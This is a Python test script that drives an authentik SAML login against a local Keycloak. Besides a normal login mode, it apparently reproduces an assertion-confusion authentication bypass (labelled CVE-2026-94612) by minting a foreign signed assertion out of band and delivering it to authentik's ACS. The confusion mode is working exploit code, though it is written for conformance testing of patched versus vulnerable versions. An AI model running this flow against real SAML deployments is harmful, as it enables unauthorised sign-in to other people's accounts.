"""Drive authentik's SAML Source login against Keycloak, like a browser, and report whether authentik signed the
user in. Two modes:

  --mode conforming   a normal SP-initiated login through authentik's SAML Source.
  --mode confusion    the assertion-confusion attack of CVE-2026-94612: authentik starts a login (its AuthnRequest
                      is sent to Keycloak), but the browser delivers to authentik's ACS a validly signed assertion
                      that Keycloak issued for a different SP (sp-b-foreign), captured from a separate login and
                      not issued in answer to authentik's request. The patched authentik rejects it; the vulnerable
                      one accepts it and signs the user in.

Prints only status lines, never credentials or assertions. --proxy sends the authentik-session traffic (T1, the
ACS post, and the app access) through the MSC Logger proxy; the foreign assertion is minted directly, out of band.
"""
import argparse, base64, html, html.parser, http.cookiejar, os, re, urllib.parse, urllib.request, zlib

HERE = os.path.dirname(os.path.abspath(__file__))
ENV = dict(l.strip().split('=', 1) for l in open(os.path.join(HERE, '..', 'msc-drawer-conformance-keycloak', '.env'))
           if '=' in l and not l.startswith('#'))
AK = os.environ.get('AK_URL', 'http://localhost:9100')
KC = os.environ.get('KC_URL', 'http://localhost:8080')
KC_SSO = KC + '/realms/msc-study/protocol/saml'
SAMLP, SAML = 'urn:oasis:names:tc:SAML:2.0:protocol', 'urn:oasis:names:tc:SAML:2.0:assertion'
SPB_ENTITY, SPB_ACS = 'sp-b-foreign', 'http://localhost:6060/acs'
# authentik's own SP (the Keycloak client sp-a): entityID and ACS of the SAML Source under test.
AK_ENTITY, AK_ACS = AK + '/source/saml/kc/metadata/', AK + '/source/saml/kc/acs/'

ap = argparse.ArgumentParser()
ap.add_argument('--mode', choices=['conforming', 'confusion'], default='conforming')
# which foreign assertion the confusion mode mints:
#   authentik -> addressed to authentik's own SP (Recipient/Audience correct, only InResponseTo unissued)
#   other     -> addressed to a different SP, sp-b-foreign (Recipient/Audience also point elsewhere)
ap.add_argument('--foreign', choices=['authentik', 'other'], default='authentik')
ap.add_argument('--proxy')
args = ap.parse_args()


class Forms(html.parser.HTMLParser):
    def __init__(self):
        super().__init__(); self.login = None; self.post = None; self._cur = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == 'form':
            if a.get('id') == 'kc-form-login':
                self.login = a.get('action')
            self._cur = (a.get('action'), {})
        elif tag == 'input' and self._cur is not None and a.get('name'):
            self._cur[1][a['name']] = a.get('value') or ''

    def handle_endtag(self, tag):
        if tag == 'form' and self._cur is not None:
            if 'SAMLResponse' in self._cur[1] or 'SAMLRequest' in self._cur[1]:
                self.post = self._cur
            self._cur = None


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def new_opener(proxy):
    jar = http.cookiejar.CookieJar()
    return jar, urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), NoRedirect(),
        urllib.request.ProxyHandler({'http': proxy} if proxy else {}))


def fetch(opener, jar, url, data=None, ctype=None):
    for c in jar:
        c.secure = False
    req = urllib.request.Request(url, data=data)
    if ctype:
        req.add_header('Content-Type', ctype)
    try:
        r = opener.open(req, timeout=25)
        return r.status, r.headers.get('Location'), r.read().decode(errors='replace')
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get('Location'), e.read().decode(errors='replace')
    except Exception as e:
        return 0, None, f'connection failed ({type(e).__name__})'


def follow(opener, jar, url, data=None, max_hops=8, stop_netloc=None):
    for _ in range(max_hops):
        status, loc, body = fetch(opener, jar, url, data); data = None
        u = urllib.parse.urlparse(url)
        print(f'  {status} {u.netloc}{u.path}' + (f' -> {urllib.parse.urlparse(loc).netloc}{urllib.parse.urlparse(loc).path}' if loc else ''))
        if stop_netloc and loc and urllib.parse.urlparse(loc).netloc == stop_netloc:
            return status, loc, body
        if not loc:
            return status, url, body
        url = urllib.parse.urljoin(url, loc)
    return status, url, body


def kc_login_and_capture(opener, jar, start_url):
    """Follow a Keycloak SAML login from start_url, submit credentials, return the (action, fields) auto-POST form."""
    status, url, body = follow(opener, jar, start_url)
    f = Forms(); f.feed(body)
    if f.post:
        return f.post
    if not f.login:
        return None
    data = urllib.parse.urlencode({'username': ENV['TEST_USER'], 'password': ENV['TEST_USER_PASSWORD'], 'credentialId': ''}).encode()
    print('  submit credentials at Keycloak')
    status, url, body = follow(opener, jar, html.unescape(f.login), data)
    g = Forms(); g.feed(body)
    return g.post


def authn_request_for(entity, acs):
    """Mint an (unsigned) AuthnRequest with a fresh ID for the given SP, out of band. Keycloak answers it with a
    validly signed Response whose InResponseTo is this fresh ID, which authentik never issued in the session under
    test. Returns (ID, deflated+base64 SAMLRequest)."""
    import secrets, datetime
    rid = 'id-' + secrets.token_hex(16)
    now = datetime.datetime.now(datetime.timezone.utc).strftime('%Y-%m-%dT%H:%M:%SZ')
    xml = (f'<samlp:AuthnRequest xmlns:samlp="{SAMLP}" xmlns:saml="{SAML}" ID="{rid}" Version="2.0" '
           f'IssueInstant="{now}" Destination="{KC_SSO}" AssertionConsumerServiceURL="{acs}" '
           f'ProtocolBinding="urn:oasis:names:tc:SAML:2.0:bindings:HTTP-POST">'
           f'<saml:Issuer>{entity}</saml:Issuer></samlp:AuthnRequest>')
    c = zlib.compressobj(wbits=-15)
    return rid, base64.b64encode(c.compress(xml.encode()) + c.flush()).decode()


def run_flow(opener, jar, next_path):
    """Drive the authentik flow executor to completion after the ACS handed off to a flow (non-interactive for a
    linked user). Returns when it redirects away (login done) or when an interactive stage blocks it."""
    import json
    slug = next_path.strip('/').split('/')[-1]
    url = AK + f'/api/v3/flows/executor/{slug}/?query='
    for _ in range(8):
        st, loc, body = fetch(opener, jar, url)
        try:
            ch = json.loads(body)
        except Exception:
            print(f'  flow {slug}: non-JSON ({st})'); return
        comp = ch.get('component', ch.get('type', '?'))
        print(f'  flow {slug}: {comp}')
        if comp in ('xak-flow-redirect', 'redirect'):
            to = ch.get('to', '/')
            follow(opener, jar, urllib.parse.urljoin(AK, to))
            return
        # advance a non-interactive stage by posting it back
        st, loc, body2 = fetch(opener, jar, url, json.dumps({}).encode(), ctype='application/json')
        if body2 == body:
            print('  flow blocked on an interactive stage'); return


def app_access(opener, jar):
    """The browser's first request to the application after the ACS (the model's T4). A real browser issues it only
    after the SP accepted the Response and redirected onward; we call it only when the ACS succeeded, so a rejected
    login leaves no T4 in the capture (as a rejected browser navigation would)."""
    st, loc, body = fetch(opener, jar, AK + '/api/v3/core/users/me/')
    m = re.search(r'"username":"([^"]*)"', body)
    user = m.group(1) if m else '?'
    print(f'  app access /api/v3/core/users/me/ -> {st} user={user}')
    return user == ENV['TEST_USER']


def acs_accepted(final_url):
    """The ACS accepted the Response iff it handed the browser on to authentik's flow (a rejection returns 4xx)."""
    return '/if/flow/' in final_url


print('mode:', args.mode)
jar, opener = new_opener(args.proxy)

if args.mode == 'conforming':
    print('start authentik SP-initiated login')
    post = kc_login_and_capture(opener, jar, AK + '/source/saml/kc/')
    if not post:
        print('outcome: no SAMLResponse from Keycloak'); raise SystemExit(0)
    action, fields = post
    if os.environ.get('SHOW_BODY') and 'SAMLResponse' in fields:
        import xml.etree.ElementTree as ET
        xr = base64.b64decode(fields['SAMLResponse']).decode(errors='replace')
        for tag in ('Status', 'Conditions', 'Audience', 'SubjectConfirmationData', 'Assertion'):
            mm = re.search(r'<[^>]*' + tag + r'\b[^>]*>', xr)
            print('   ', tag, '::', (mm.group(0)[:150] if mm else 'absent'))
        rid = re.search(r'InResponseTo="([^"]*)"', xr)
        print('    InResponseTo ::', rid.group(1) if rid else 'absent')
    if os.environ.get('DUMP_RESP'):
        open(os.environ['DUMP_RESP'], 'w').write(fields.get('SAMLResponse', ''))
        print('  dumped SAMLResponse to', os.environ['DUMP_RESP'])
    print(f'post SAML form to {urllib.parse.urlparse(action).netloc}{urllib.parse.urlparse(action).path}')
    st, final_url, body = follow(opener, jar, html.unescape(action), urllib.parse.urlencode(fields).encode())
    if os.environ.get('SHOW_BODY'):
        open('/tmp/acs_body.html', 'w').write(body)
        m = re.search(r'message["\s:>]+([^"<]{5,160})', body) or re.search(r'(Mismatched|Missing|Invalid|not allowed|expired|not valid|Replay|Unsupported)[^<"]{0,120}', body)
        print('  ACS error message:', (m.group(0) if m else '(not found; raw in /tmp/acs_body.html)')[:160])
    ok = False
    if acs_accepted(final_url):
        run_flow(opener, jar, final_url)
        ok = app_access(opener, jar)   # T4, only after the ACS accepted the Response
    print('outcome:', 'signed in' if ok else 'not signed in')

else:  # confusion
    print('start authentik SP-initiated login (authentik AuthnRequest reaches Keycloak as T1)')
    # one hop: authentik -> 302 to Keycloak; the browser's GET to Keycloak carries authentik's AuthnRequest (T1)
    status, loc, body = fetch(opener, jar, AK + '/source/saml/kc/')
    print(f'  {status} {AK}/source/saml/kc/ -> {urllib.parse.urlparse(loc).netloc if loc else ""}')
    if loc:
        st2, _, _ = fetch(opener, jar, loc)   # the GET to Keycloak with authentik's SAMLRequest, through the proxy
        print(f'  {st2} {urllib.parse.urlparse(loc).netloc}{urllib.parse.urlparse(loc).path} (authentik AuthnRequest)')
    # mint a foreign assertion addressed to authentik's own SP (sp-a), out of band (no proxy), in a separate
    # Keycloak session: its Audience and Recipient are authentik's (so C5/C6 hold), but its InResponseTo is a
    # request ID authentik never issued in the session under test (so C2/C3 are violated) -- exactly CVE-2026-94612.
    jar2, opener2 = new_opener(None)
    entity, acs_target = (AK_ENTITY, AK_ACS) if args.foreign == 'authentik' else (SPB_ENTITY, SPB_ACS)
    rid, sr = authn_request_for(entity, acs_target)
    post = kc_login_and_capture(opener2, jar2, KC_SSO + '?' + urllib.parse.urlencode({'SAMLRequest': sr}))
    if not post:
        print('outcome: could not mint foreign assertion'); raise SystemExit(0)
    foreign = dict(post[1])
    print(f'  minted a foreign assertion issued by Keycloak for {entity}, not requested by this session')
    # deliver the foreign assertion to authentik's ACS in the authentik session, through the proxy
    acs = AK + '/source/saml/kc/acs/'
    print(f'deliver the foreign assertion to authentik ACS {urllib.parse.urlparse(acs).path}')
    st, final_url, body = follow(opener, jar, acs, urllib.parse.urlencode(foreign).encode())
    ok = False
    if acs_accepted(final_url):
        run_flow(opener, jar, final_url)
        ok = app_access(opener, jar)   # T4, only after the ACS accepted the Response
    print('outcome:', 'signed in' if ok else 'not signed in')
